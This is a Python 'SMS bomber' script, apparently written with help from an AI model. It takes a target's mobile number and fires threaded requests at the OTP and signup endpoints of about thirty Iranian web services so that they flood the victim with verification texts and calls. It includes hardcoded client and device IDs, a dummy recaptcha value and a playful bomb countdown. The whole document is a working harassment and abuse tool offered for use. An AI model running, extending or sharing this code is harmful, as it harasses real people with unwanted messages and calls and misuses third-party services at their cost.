# --- FINAL ADVANCED TERMINAL BOMBER (with Animation) ---
# Programmer: Midas_ir
# Telegram: @Midas_ir
# Developed in collaboration with Google's Gemini AI
# ------------------------------------------------------

import subprocess
import sys
import json
import threading
import time
import os
import random
import string
import itertools

# Auto-installer for the 'requests' library
try:
    import requests
except ImportError:
    print("Library 'requests' not found. Attempting to install...")
    try:
        subprocess.check_call([sys.executable, "-m", "pip", "install", "requests"])
        print("✅ 'requests' installed successfully.")
        import requests
    except Exception as e:
        print(f"❌ Failed to install 'requests'. Please install it manually using: pip install requests")
        print(f"Error: {e}")
        sys.exit()

# Function to clear the terminal screen
def clear_screen():
    os.system('cls' if os.name == 'nt' else 'clear')

# ======================= SERVICE CONFIGURATION (34 SERVICES) =======================
SERVICES = {
    "sabzlearn": {"name": "سبزلرن", "method": "POST", "content_type": "form-data", "generates_data": True, "url": "https://sabzlearn.ir/wp-admin/admin-ajax.php", "payload_template": {"action": "sthe_signup_otp", "username": "{random_username}", "phone": "{phone_number}", "email": "{random_email}", "pass": "2021amir"}},
    "abantether": {"name": "آبان تتر", "method": "POST", "url": "https://api.abantether.com/api/v2/auths/register/phone/send", "payload_template": '{{"phone_number": "{phone_number}"}}'},
    "aparat_sms": {"name": "آپارات (پیامک)", "method": "POST", "url": "https://www.aparat.com/api/fa/v1/user/Authenticate/signup_step1?callbackType=postmessage&origin=https%3A%2F%2Fwww.aparat.com", "payload_template": '{{"account": "{phone_number}"}}'},
    "aparat_call": {"name": "آپارات (تماس)", "method": "POST", "url": "https://www.aparat.com/api/fa/v1/user/Authenticate/signup_step1?callbackType=postmessage&origin=https%3A%2F%2Fwww.aparat.com", "payload_template": '{{"account": "{phone_number}", "codepass_type": "otp", "otp_type": "call"}}'},
    "balad": {"name": "بلد", "method": "POST", "url": "https://account.api.balad.ir/api/web/auth/login/", "payload_template": '{{"phone_number": "{phone_number}", "os_type": "WEB"}}'},
    "banimode": {"name": "بانی مد", "method": "POST", "url": "https://mobapi.banimode.com/api/v2/auth/request", "payload_template": '{{"phone": "{phone_number}"}}'},
    "basalam": {"name": "باسلام", "method": "POST", "url": "https://auth.basalam.com/otp/request", "payload_template": '{{"mobile": "{phone_number}"}}'},
    "bimebazar_sms": {"name": "بیمه بازار (پیامک)", "method": "POST", "url": "https://bimebazar.com/accounts/api/login_sec/", "payload_template": '{{"type": "sms", "username": "{phone_number}"}}'},
    "bimebazar_call": {"name": "بیمه بازار (تماس)", "method": "POST", "url": "https://bimebazar.com/accounts/api/login_sec/", "payload_template": '{{"type": "call", "username": "{phone_number}"}}'},
    "cafebazaar": {"name": "کافه‌بازار", "method": "POST", "url": "https://api.cafebazaar.ir/rest-v1/process/GetOtpTokenRequest", "payload_template": '{{"properties": {{"language": 2, "clientID": "thoygspdlpa8egk8ayn3ovtho5laran0", "clientVersion": "web", "deviceID": "thoygspdlpa8egk8ayn3ovtho5laran0"}}, "singleRequest": {{"getOtpTokenRequest": {{"username": "{phone_number}"}}}}}}', "phone_format": "98"},
    "cinematicket": {"name": "سینماتیکت", "method": "POST", "url": "https://cinematicket.org/api/v1/users/signup", "payload_template": '{{"phone_number": "{phone_number}", "recaptcha": "test"}}'},
    "digikala": { "name": "دیجی‌کالا", "method": "POST", "url": "https://api.digikala.com/v1/user/login-register/", "payload_template": '{{"username": "{phone_number}"}}'},
    "divar": { "name": "دیوار", "method": "POST", "url": "https://api.divar.ir/v5/auth/authenticate", "payload_template": '{{"phone": "{phone_number}"}}'},
    "fidibo": {"name": "فیدیبو", "method": "POST", "url": "https://api.fidibo.com/identity/login/prepare", "payload_template": '{{"username": "{phone_number}"}}', "phone_format": "98-", "headers": {"device-uuid": "f4de1990-9f87-11f0-a21e-131fc7765843"}},
    "filimo": {"name": "فیلیمو", "method": "POST", "url": "https://www.filimo.com/api/fa/v1/user/Login/request", "payload_template": '{{"account": "{phone_number}"}}'},
    "ino": { "name": "آینو (ino.school)", "method": "GET", "url_template": "https://ino.school/api-v2/accounts/auth/login-otp?phoneNumber={phone_number}"},
    "khanoumi": {"name": "خانومی", "method": "POST", "content_type": "form-data", "url": "https://accounts.khanoumi.com/api/nim/v1/account/login/init", "payload_template": {"applicationId": "b92fdd0f-a44d-4fcc-a2db-6d955cce2f5e", "loginIdentifier": "{phone_number}", "loginSchemeName": "sms"}},
    "namava": {"name": "نماوا", "method": "POST", "url": "https://api.namava.ir/api/v1.0/accounts/login-by-phone", "payload_template": '{{"UserName": "{phone_number}"}}', "phone_format": "plus98"},
    "nopshop": {"name": "NopShop", "method": "GET", "url_template": "https://nopshop.ir/Customer/ActivationCode?Username={phone_number}&returnUrl=%2Fproduct%2Fregister-and-login-using-mobilephone-number"},
    "okex": {"name": "اوکی اکس", "method": "POST", "requires_password": True, "url": "https://azapi.ok-ex.io/api/v1/users/register?lang=fa", "payload_template": '{{"email": "{phone_number}", "password": "{password}", "refer_code": "", "type": "mobile"}}'},
    "pindo": { "name": "پیندو", "method": "POST", "url": "https://api.pindo.ir/v1/user/login-register/", "payload_template": '{{"username": "{phone_number}"}}'},
    "sheypoor": {"name": "شیپور", "method": "POST", "url": "https://www.sheypoor.com/api/v10.0.0/auth/send", "payload_template": '{{"phone": "{phone_number}"}}', "headers": {"Origin": "https://www.sheypoor.com", "Referer": "https://www.sheypoor.com/"}},
    "sms_ir": {"name": "sms.ir", "method": "POST", "url": "https://appapi.sms.ir/api/app/auth/otp", "payload_template": '{{"isViaExternalLink": false, "mobile": "{phone_number}", "refCode": null}}'},
    "snapp_doctor": { "name": "اسنپ دکتر", "method": "GET", "url_template": "https://api.snapp.doctor/userauth/otp?mobile={phone_number}"},
    "snapp_link": { "name": "اسنپ (ارسال لینک)", "method": "POST", "url": "https://api.snapp.ir/api/v1/sms/link", "payload_template": '{{"phone": "{phone_number}"}}'},
    "snapp_market": { "name": "اسنپ مارکت", "method": "POST", "url_template": "https://api.snapp.market/mart/v1/user/loginMobileWithNoPass?cellphone={phone_number}", "payload_template": "{{}}"},
    "snappfood": {"name": "اسنپ‌فود", "method": "POST", "url": "https://snappfood.ir/mobile/api/v1/user/loginMobile", "payload_template": '{{"cellphone": "{phone_number}"}}'},
    "taaghche": {"name": "طاقچه", "method": "POST", "url": "https://gw.taaghche.com/v4/site/auth/login", "payload_template": '{{"contact": "{phone_number}"}}', "headers": {"Origin": "https://taaghche.com", "Referer": "https://taaghche.com/"}},
    "tapsi": { "name": "تپسی", "method": "POST", "url": "https://accounts-api.tapsi.ir/api/v1/sso-user/auth", "payload_template": '{{"phone_number": "{phone_number}", "selected_step_key": "PROMPT_FOR_SMS_CODE"}}', "headers": {"origin": "https://accounts.tapsi.ir", "referer": "https://accounts.tapsi.ir/"}},
    "telewebion": {"name": "تلوبیون", "method": "POST", "url": "https://gateway.telewebion.com/shenaseh/api/v2/auth/step-one", "payload_template": '{{"code": "{phone_code}", "phone": "{phone_body}", "smsStatus": "default"}}', "phone_format": "split_98"},
    "torob": { "name": "ترب", "method": "GET", "url_template": "https://api.torob.com/v4/user/phone/send-pin/?phone_number={phone_number}&source=next_desktop"}
}
# ====================================================================================

sending_complete = False

def animate_sending():
    for c in itertools.cycle(['|', '/', '-', '\\']):
        if sending_complete:
            break
        sys.stdout.write(f'\rSending... {c}')
        sys.stdout.flush()
        time.sleep(0.1)

def execute_request(service_key, phone_number):
    try:
        service_config = SERVICES[service_key]
        if service_config.get("requires_password"): return

        service_method = service_config.get("method", "POST").upper()
        content_type = service_config.get("content_type", "json")
        base_headers = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36"}
        headers = {**base_headers, **service_config.get("headers", {})}
        
        format_args = {"phone_number": phone_number}
        if service_config.get("generates_data"):
            rand_str = ''.join(random.choices(string.ascii_lowercase + string.digits, k=8))
            format_args["random_username"] = rand_str; format_args["random_email"] = f"{rand_str}@gmail.com"

        phone_to_use = phone_number
        phone_format = service_config.get("phone_format")
        if phone_number.startswith('0'):
            if phone_format == "plus98": phone_to_use = "+98" + phone_number[1:]
            elif phone_format == "98": phone_to_use = "98" + phone_number[1:]
            elif phone_format == "98-": phone_to_use = "98-" + phone_number[1:]
        format_args["phone_number"] = phone_to_use
        
        if phone_format == "split_98" and phone_number.startswith('0'):
            format_args["phone_code"] = "98"; format_args["phone_body"] = phone_number[1:]
            
        api_url = service_config.get('url') or service_config.get('url_template', '').format(**format_args)
        
        if service_method == "GET":
            requests.get(api_url, headers=headers, timeout=10)
        elif service_method == "POST":
            data_to_send = None
            if content_type == "json":
                payload_str = service_config.get('payload_template', '{}')
                payload = json.loads(payload_str.format(**format_args)) if payload_str != '{}' else None
                data_to_send = json.dumps(payload) if payload is not None else None
                if data_to_send or payload_str == '{}': headers["Content-Type"] = "application/json;charset=UTF-8"
            elif content_type == "form-data":
                payload_template = service_config.get('payload_template', {})
                data_to_send = {k: v.format(**format_args) if isinstance(v, str) and "{" in v else v for k, v in payload_template.items()}
            requests.post(api_url, data=data_to_send, headers=headers, timeout=10)
    except Exception:
        pass

def animate_startup():
    clear_screen()
    steps = ["...::[ BOMBING SYSTEM LOADING ]::...", "...::[ CHECKING DETONATORS ]::...", "...::[ SYNCING WITH SERVERS ]::...", "...::[ SYSTEM ACTIVATED ]::..."]
    for step in steps:
        print(step); time.sleep(0.5)
    time.sleep(3)

def show_bomb():
    clear_screen()
    bomb_art = """
         ,--.!,
      __/   -*-
    ,',   . .
   ( (    ) )
    `-|   |-'
      |   |
      |   |
   ,--'   '--,
   `---------'
   
    BOMB HAS BEEN PLANTED
"""
    print(bomb_art)

if __name__ == "__main__":
    animate_startup()
    show_bomb()
    
    phone = input("Enter the target mobile number: ")
    if not phone.isdigit() or len(phone) != 11:
        print("\n[!] Invalid mobile number. Operation aborted."); sys.exit()

    confirm = input(f"Initiate operation for number {phone}? [Y/N]: ").lower()
    if confirm != 'y':
        print("\n[!] Operation aborted by user."); sys.exit()

    print("\n[+] Operation initiated...")
    
    animation_thread = threading.Thread(target=animate_sending)
    animation_thread.daemon = True
    animation_thread.start()
    
    threads = []
    for service_key in SERVICES:
        if "غیرفعال" not in SERVICES[service_key]["name"]:
            thread = threading.Thread(target=execute_request, args=(service_key, phone))
            threads.append(thread)
            thread.start()
            time.sleep(0.05) 

    for thread in threads:
        thread.join()

    sending_complete = True
    time.sleep(0.2)
    sys.stdout.write('\r' + ' ' * 20 + '\r') # Clear the animation line
    
    print("\n[✅] Process finished successfully.")
    print("[💣] The program will detonate after the countdown...")

    for i in range(10, 0, -1):
        print(f"\r   >>> Detonating in {i} <<<   ", end=""); time.sleep(1)

    clear_screen()
    print("\n      \ | /"); print("    -- (💥) --"); print("      / | \ \n"); print("    💥 B O O M 💥\n")